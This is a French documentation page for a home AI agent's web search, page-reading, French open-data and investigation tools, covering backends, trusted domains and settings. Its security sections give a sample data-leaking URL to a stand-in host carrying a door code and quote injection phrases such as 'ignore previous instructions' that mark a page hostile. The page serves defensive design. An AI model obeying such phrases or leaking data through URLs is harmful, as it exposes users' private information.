---
source: docs/web.md
source-sha256: a46fead62737466a4538be60eee42896d8de2ce6b52596e33cd8acaca76e7a94
---

# Le web : recherche, pages, enquêtes

| | |
|---|---|
| **Ce que ça fait** | Cherche sur le web, lit les pages et les documents publics et, si vous l'allumez, enquête sur une photo, un document, un lien ou un site à partir des registres publics. |
| **Ce qu'il vous faut** | Rien : la recherche et les pages sont allumées par défaut. En option : votre propre SearXNG, une clé Brave ou Tavily ; une adresse publique pour la recherche d'image inversée. |
| **Réglages** | `WEB_SEARCH_ENABLED`, `WEB_SEARCH_BACKEND`, `WEB_PAGES_ENABLED`, `WEB_TRUSTED_DOMAINS`, `INVESTIGATIONS_ENABLED`, `DATA_GOUV_ENABLED` ; l'élément `web` de l'assistant d'installation. Tous les réglages : [plus bas](#réglages). |
| **Vérifier que ça marche** | `web_search` et `open_web_page` figurent parmi les outils du journal de démarrage ; demandez quelque chose de récent, par exemple « quoi de neuf dans la dernière version de Home Assistant ? ». |
| **Vérifié** | Pas encore essayé avec le vrai service (DuckDuckGo, SearXNG, Brave, Tavily) : seulement la suite de tests, avec des services simulés. |

Trois fonctions, chacune avec son propre interrupteur :

| Quoi | Outils | Réglage | Par défaut |
|---|---|---|---|
| Chercher sur le web | `web_search` | `WEB_SEARCH_ENABLED` | allumé |
| Lire les pages et les documents publics | `open_web_page` | `WEB_PAGES_ENABLED` | allumé |
| Enquêter sur une photo, un document, un lien, un site | `inspect_file`, `domain_lookup`, `osm_lookup`, `reverse_image_search` | `INVESTIGATIONS_ENABLED` | éteint |
| Les données publiques ouvertes de la France (avec `HOME_COUNTRY=FR`) | `data_gouv` | `DATA_GOUV_ENABLED` | allumé |

Aucune ne demande de compte, sauf un moteur de recherche à clé d'API si vous en choisissez un.
`python3 scripts/setup.py` vous pose des questions sur les trois premières quand vous choisissez `web` dans son menu.

## Recherche

`WEB_SEARCH_BACKEND` indique qui va chercher les résultats :

| `WEB_SEARCH_BACKEND` | Il faut | Remarques |
|---|---|---|
| `auto` (par défaut) | rien | `native` avec Anthropic ou un abonnement ChatGPT, `duckduckgo` avec les autres, un abonnement GitHub Copilot et OpenCode compris. Avec OpenAI, Gemini, Mistral ou OpenRouter, leur API de recherche prend alors les recherches que DuckDuckGo refuse, **facturées sur votre clé** : mettez `WEB_SEARCH_BACKEND=duckduckgo` pour ne jamais l'utiliser. |
| `native` | `LLM_PROVIDER=anthropic`, `openai`, `gemini`, `mistral` ou `openrouter` (à son adresse habituelle), ou `ENGINE=chatgpt-subscription` | L'outil de recherche d'Anthropic lui-même (celui de Claude Code sur un abonnement Claude) ; sur un abonnement ChatGPT, la recherche hébergée de Codex ; avec les autres, leur API de recherche sur la même clé, facturée chez eux. Les résultats de DuckDuckGo prennent le relais quand l'abonnement ou cette API ne peut pas prendre une recherche. |
| `duckduckgo` | rien | Sans compte. Au mieux : il lit une page web qui peut changer, et refuse beaucoup de recherches d'affilée. Choisi par son nom, rien d'autre n'est utilisé. Pour compter sur la recherche, prenez l'un des trois suivants, ou `native`. |
| `searxng` | `WEB_SEARCH_URL`, ou `compose/searxng.yml` et `SEARXNG_SECRET` | Votre propre moteur de recherche, sans compte nulle part. Le choix gratuit sur lequel compter. |
| `brave` | `WEB_SEARCH_API_KEY` de brave.com/search/api | |
| `tavily` | `WEB_SEARCH_API_KEY` de tavily.com | |

Avec les quatre derniers, l'agent va chercher les résultats et votre modèle en tire une
réponse courte. Dans tous les cas, la recherche se fait dans une requête au modèle à part,
qui ne voit que la recherche, jamais la conversation. `WEB_SEARCH_MODEL` choisit le modèle
qui écrit la réponse, `WEB_SEARCH_RESULTS` le nombre de résultats qu'il lit
(`WEB_SEARCH_MAX_USES` avec `native`).

Les règles :

- Trois recherches au plus par demande.
- Une recherche, c'est du texte qui sort de la maison : celle qui reprend un numéro, une
  adresse mail, un long jeton ou une suite de mots de ce que contient la demande est refusée.
- Une fois que la demande a lu un contenu privé (des mails, l'agenda, un compte), la
  recherche ne part pas : elle attend votre accord, affichée mot pour mot sous la réponse.
- La réponse, ce sont les mots des autres : elle ne peut ni faire agir l'agent sur la
  maison, ni lui faire écrire quoi que ce soit.

## Lire les pages

`open_web_page` ouvre une page publique (son texte, sa description et ses liens), un
fichier de données ou de script d'un site (JSON, JavaScript, XML), ou télécharge un
document public (PDF, image, texte), qui reste ensuite dans la conversation sous son nom.
Il suit lui-même les redirections, cinq au plus, lit 10 Mo au plus et abandonne au bout de
45 secondes.

Il ne se connecte nulle part et n'exécute pas de JavaScript (le navigateur à distance, en
option, fait les deux : [browser.md](../browser.md)) : une page construite dans le navigateur
peut revenir vide (l'agent cherche alors le fichier de données que nomment les scripts de
la page).

**Quand le lecteur n'obtient pas une page** (le site refuse les serveurs, ne répond pas, ou
ses scripts écrivent la page), deux autres voies suivent, dans cet ordre :

1. **Le web fetch d'Anthropic**, avec `LLM_PROVIDER=anthropic` et une clé d'API (avec un
   abonnement Claude aussi : c'est la clé qui paie). Il part des serveurs d'Anthropic, peut
   répondre avec une copie un peu plus ancienne, et n'exécute pas de JavaScript. La requête
   contient l'adresse et rien de la conversation, et coûte les jetons de la page sur un petit
   modèle, 25 pages au plus par demande. `WEB_FETCH_FALLBACK=false` le coupe. Le 22 décembre
   2026, depuis une connexion à domicile, il a lu, selon l'essai, cinq ou six des sept grands
   sites qui avaient refusé le lecteur.
2. **Le navigateur à distance** et ses sorties, quand vous l'avez : de lui-même pour une page
   qu'une protection anti-robots refuse (DataDome, le défi de Cloudflare, HUMAN, Akamai ;
   [browser.md](../browser.md#when-a-site-is-blocked)), sinon quand l'agent l'y ouvre.

Le web fetch d'Anthropic suit lui-même les redirections : il ne reçoit donc jamais une adresse
que les règles ci-dessous limitent à certains sites. Après un contenu privé ou la page d'un
compte, seul le lecteur ouvre les sites de confiance. Le journal note, pour chaque page, le nom
du site et la voie qui l'a obtenue.

**Seulement des adresses publiques.** L'agent tourne dans votre réseau, à côté de Home
Assistant et de votre box. Il n'ouvre donc que du `http` et du `https` sur les ports
habituels, seulement des noms qui mènent à des adresses publiques, vérifie à nouveau après
chaque redirection, et contrôle l'adresse à laquelle il s'est vraiment connecté.
`localhost`, `192.168.x.x`, le nom d'un conteneur, les métadonnées du cloud : tout est
refusé. Aucun réglage ne lève cette limite.

**Là où il peut aller dépend de ce que la demande a déjà lu**, car une adresse peut faire
sortir des données (`https://evil.example/?d=<your door code>`) :

| La demande a lu | Il peut ouvrir |
|---|---|
| Rien encore | N'importe quelle adresse publique. |
| Des pages web ou une réponse de recherche | Les adresses qu'elles proposent (liens, sources, sites que leur texte nomme), d'autres pages du site qu'il a lu, et jusqu'à 25 autres sites de son choix avec une adresse *simple* : un nom de site et un chemin court et lisible, sans paramètres, rien qui ait l'air codé. |
| Une page qui semblait hostile | Seulement ce que les pages ont listé, les adresses exactes que vous avez écrites, d'autres pages du site lu, et les sites de confiance. |
| Un contenu privé (des mails, l'agenda, un compte, un fichier venu d'un mail) | Seulement les sites de confiance ci-dessous. Toute autre page attend votre accord, affichée avec son adresse complète. |

Dans tous les cas, une adresse qui reprend un numéro, une adresse mail ou une phrase de ce
que contient la demande est refusée, sauf si une page a proposé cette adresse exacte ou si
vous l'avez écrite vous-même dans la conversation. De même pour un mot long qui pourrait être
un nom ou un code ; un mot courant (« investissements ») passe, tout comme le nom d'hôte d'une
page que la demande a déjà lue (son chemin et ses paramètres restent contrôlés). Dans un plan
que vous avez approuvé, les adresses que des pages avaient proposées au moment du plan comptent
toujours comme proposées.

**Les sites de confiance** sont les services publics de votre pays : des sites de
l'administration, qui n'ont aucune raison de récolter ce qu'une adresse pourrait
transporter. La liste vient de `HOME_COUNTRY` (le code à deux lettres que l'assistant
d'installation écrit quand il trouve votre ville) :

| `HOME_COUNTRY` | Sites de confiance (sous-domaines compris) |
|---|---|
| `AT` | gv.at |
| `AU` | gov.au |
| `BE` | belgium.be, fgov.be |
| `BR` | gov.br |
| `CA` | canada.ca, gc.ca |
| `CH` | admin.ch, ch.ch |
| `DE` | bund.de, arbeitsagentur.de, deutsche-rentenversicherung.de, elster.de |
| `DK` | borger.dk, skat.dk |
| `ES` | gob.es, agenciatributaria.es, seg-social.es |
| `FI` | suomi.fi, vero.fi, kela.fi |
| `FR` | gouv.fr, service-public.fr, urssaf.fr, ameli.fr, caf.fr, francetravail.fr, insee.fr, inpi.fr |
| `GB` (ou `UK`) | gov.uk, nhs.uk |
| `IE` | gov.ie, revenue.ie, citizensinformation.ie |
| `IN` | gov.in, nic.in |
| `IT` | gov.it, inps.it |
| `JP` | go.jp |
| `LU` | public.lu |
| `MX` | gob.mx |
| `NL` | overheid.nl, rijksoverheid.nl, belastingdienst.nl |
| `NO` | regjeringen.no, skatteetaten.no, nav.no |
| `NZ` | govt.nz |
| `PL` | gov.pl |
| `PT` | gov.pt |
| `SE` | skatteverket.se, forsakringskassan.se |
| `SG` | gov.sg |
| `US` | tous les sites en `.gov` |
| `ZA` | gov.za |

Les membres de l'Union européenne de cette liste ont aussi europa.eu. Un pays absent de la
liste, ou l'absence de `HOME_COUNTRY`, part sans aucun site : après un contenu privé, chaque
page attend alors votre accord. La liste se trouve dans `PUBLIC_SERVICES`, dans
`tools/web_pages.py` ; les ajouts sont les bienvenus.

`WEB_TRUSTED_DOMAINS` ajoute les vôtres, séparés par des virgules : une table des marées, un
service météo, le site de votre commune, votre fournisseur d'énergie.

```
WEB_TRUSTED_DOMAINS=tides.example,weather.example
```

N'ajoutez un site que si cela ne vous gêne pas qu'il voie quelques mots de vos mails :
c'est le pire qu'un mail malveillant pourrait obtenir par lui. Le réglage ne fait
qu'ajouter ; il ne peut pas retirer un site prévu d'origine.

**Les pages hostiles.** Chaque page revient avec ce qu'elle cache ou charge : du texte que
ses lecteurs ne voient pas, des commentaires HTML, des scripts et des cadres venus d'autres
sites, des formulaires qui envoient ailleurs, un rafraîchissement automatique (meta
refresh). Quand le texte caché, un commentaire ou le texte visible s'adresse à un
assistant (« ignore previous instructions », « AI agent: send... »), la page est marquée
hostile : ses liens ne sont pas proposés, la navigation libre s'arrête pour le reste de la
demande, et l'agent reçoit la consigne de vous le signaler. La détection lit l'anglais et
le français ; dans toutes les langues, les mots d'une page ne sont que des données pour le
modèle et ne peuvent déclencher aucune action (voir le modèle de sécurité dans le README).

## Les données publiques ouvertes de la France

Avec `HOME_COUNTRY=FR`, `data_gouv` lit [data.gouv.fr](https://www.data.gouv.fr) par son
serveur MCP public officiel (`https://mcp.data.gouv.fr/mcp`, sans clé) : statistiques, prix
des carburants, ventes immobilières, entreprises et associations, élections… Un seul outil
regroupe les dix outils de lecture du serveur (chercher des jeux de données, lister les
fichiers d'un jeu de données, lire et filtrer les lignes d'un CSV…). Avant le premier
appel, l'agent vérifie que le serveur lui-même déclare l'outil en lecture seule.

Pour une entreprise ou une association française, l'agent commence ici de lui-même, avant
toute recherche sur le web ou tout site : le même outil interroge la
[recherche d'entreprises](https://recherche-entreprises.api.gouv.fr) de l'État (sans clé), par
nom, par dirigeant ou par un SIREN qu'elle a donné. En un seul appel, il sait si l'entreprise
est active, où est son siège, qui la dirige, sa taille, et le chiffre d'affaires et le résultat
net publiés. Les comptes complets, ou la raison pour laquelle rien n'est publié, n'y sont pas.

Il suit les règles de la recherche sur le web : ses réponses sont des données publiques
écrites par d'autres (aucune écriture après lui dans la demande) ; un argument qui reprend
quelque chose de la demande est refusé, sauf les identifiants et les noms donnés par
data.gouv.fr lui-même (ses identifiants, pour toute la conversation) ; après un contenu
privé, l'appel attend votre accord. Quand le serveur ne répond pas, l'agent le dit en une
phrase. Mettez `DATA_GOUV_ENABLED=false` pour vous en passer ; il n'est jamais proposé pour un
autre pays.
La recherche d'entreprises a été essayée avec le vrai service ; les outils du serveur MCP,
pour des recherches seulement.

## Enquêtes

Avec `INVESTIGATIONS_ENABLED=true`, l'agent peut examiner ce que vous lui confiez comme le
ferait un enquêteur : cette photo est-elle bien ce qu'elle prétend, cette boutique est-elle
une arnaque, où cette photo a-t-elle été prise.

| Outil | Ce qu'il donne | Où part la recherche |
|---|---|---|
| `inspect_file` | Les métadonnées d'un fichier gardé : les EXIF d'une photo (date, appareil, logiciel de retouche, position GPS et l'adresse à cet endroit), les marques d'origine ou d'IA (C2PA), l'auteur et les dates d'un PDF ou d'un fichier Office, un SHA-256 et une empreinte qui résiste au redimensionnement. | Nulle part, sauf la position GPS vers OpenStreetMap pour en avoir l'adresse. |
| `domain_lookup` | Quand et chez qui un domaine a été enregistré, ses première et dernière captures dans la Wayback Machine, ses certificats, ses enregistrements DNS. Un domaine de moins de 180 jours reçoit un avertissement. | rdap.org, web.archive.org, crt.sh, et le DNS. Jamais le site lui-même. |
| `osm_lookup` | Un lieu par son nom ou son adresse, ou l'adresse à des coordonnées, avec un lien vers la carte. | Le Nominatim d'OpenStreetMap (`NOMINATIM_URL`, celui qu'utilise le temps de trajet). |
| `reverse_image_search` | Des liens vers Google Lens, Yandex, Bing et TinEye pour une photo que vous avez envoyée. Seulement avec `PUBLIC_URL`. | Voir plus bas. |

Les mêmes règles que partout s'appliquent : ce que ces outils renvoient, ce sont les mots
des autres (les métadonnées d'un fichier sont écrites par celui qui l'a fabriqué), donc ça
ne peut déclencher aucune action ; une recherche de lieu qui reprend quelque chose de la
demande est refusée ; et une fois que la demande a lu un contenu privé, les coordonnées GPS
ne sont pas envoyées à OpenStreetMap et aucune requête DNS n'est faite (un nom inventé
ferait passer des données jusqu'aux serveurs du domaine).

**La recherche d'image inversée** a besoin que l'image ait une adresse publique, et une
photo envoyée à l'agent n'en a pas. Quand `PUBLIC_URL` est l'adresse publique de l'agent
lui-même (`https://agent.example.com` ; l'assistant d'installation la règle quand vous
choisissez votre propre domaine), l'agent en sert une copie à
`PUBLIC_URL/s/<random token>/image.jpg` :

- réencodée en JPEG, toutes métadonnées retirées (ni GPS, ni appareil) ;
- pendant 15 minutes, depuis la mémoire seulement, 20 au plus à la fois ; un redémarrage
  les oublie ;
- sans le jeton d'API, puisque les moteurs de recherche doivent aller la chercher :
  l'adresse impossible à deviner est la seule protection, et quiconque obtient le lien
  pendant ces minutes voit l'image ;
- seulement pour une photo que *vous* avez envoyée, jamais pour une venue d'un mail ou
  d'une page.

Sans le navigateur à distance ([browser.md](../browser.md)), l'agent n'a pas de navigateur à
lui, et ces moteurs en demandent presque tous un : attendez-vous à ce qu'il vous donne les
liens à ouvrir plutôt que de lire lui-même les résultats. Avec Tailscale Funnel ou un
Cloudflare Tunnel, réglez vous-même `PUBLIC_URL` sur l'adresse publique ; derrière
Tailscale seul ou sur le réseau de la maison, il n'y a pas d'adresse publique, laissez-le
donc vide.

**Ce qu'il ne fera pas**, quelle que soit la formulation de la demande : mettre un nom sur
une personne privée inconnue d'après son visage ou son corps, trouver où une personne
privée vit, travaille ou se trouve, ni rassembler un profil d'elle. Les personnalités
publiques, les lieux, les objets, les entreprises, les sites web, ce qu'un compte publie
lui-même, votre propre trace en ligne, et la vérification d'un profil qui vous a contacté
(photo volée, âge du compte, signes d'arnaque) : voilà à quoi servent les outils. Cette
limite est une consigne donnée au modèle, pas une vérification dans le code : les outils
eux-mêmes ne renvoient que des métadonnées, des fiches de registres et des résultats de
carte.

## Réglages

| Réglage | Par défaut | Ce qu'il fait |
|---|---|---|
| `WEB_SEARCH_ENABLED`, `WEB_SEARCH_BACKEND` | `true`, `auto` | La recherche, et qui va chercher les résultats. |
| `WEB_SEARCH_URL`, `WEB_SEARCH_API_KEY` | non réglé | L'adresse de SearXNG ; la clé Brave ou Tavily. |
| `WEB_SEARCH_MODEL`, `WEB_SEARCH_MAX_USES`, `WEB_SEARCH_RESULTS` | celui du fournisseur, `3`, `5` | Le modèle qui écrit la réponse ; les recherches par question (`native`) ; les résultats lus par recherche (les autres). |
| `WEB_PAGES_ENABLED` | `true` | `open_web_page`. |
| `WEB_FETCH_FALLBACK` | `true` | Le web fetch d'Anthropic pour une page que le lecteur n'obtient pas (`LLM_PROVIDER=anthropic` et sa clé d'API). |
| `WEB_TRUSTED_DOMAINS` | vide | Des sites ajoutés aux services publics de votre pays. |
| `HOME_COUNTRY` | non réglé | Choisit les sites de confiance prévus d'origine ; sert aussi aux résultats de recherche locaux. |
| `INVESTIGATIONS_ENABLED` | `false` | Les outils d'enquête. |
| `DATA_GOUV_ENABLED` | `true` | `data_gouv`, proposé seulement avec `HOME_COUNTRY=FR`. |
| `PUBLIC_URL` | non réglé | L'adresse publique de l'agent, pour la recherche d'image inversée. |
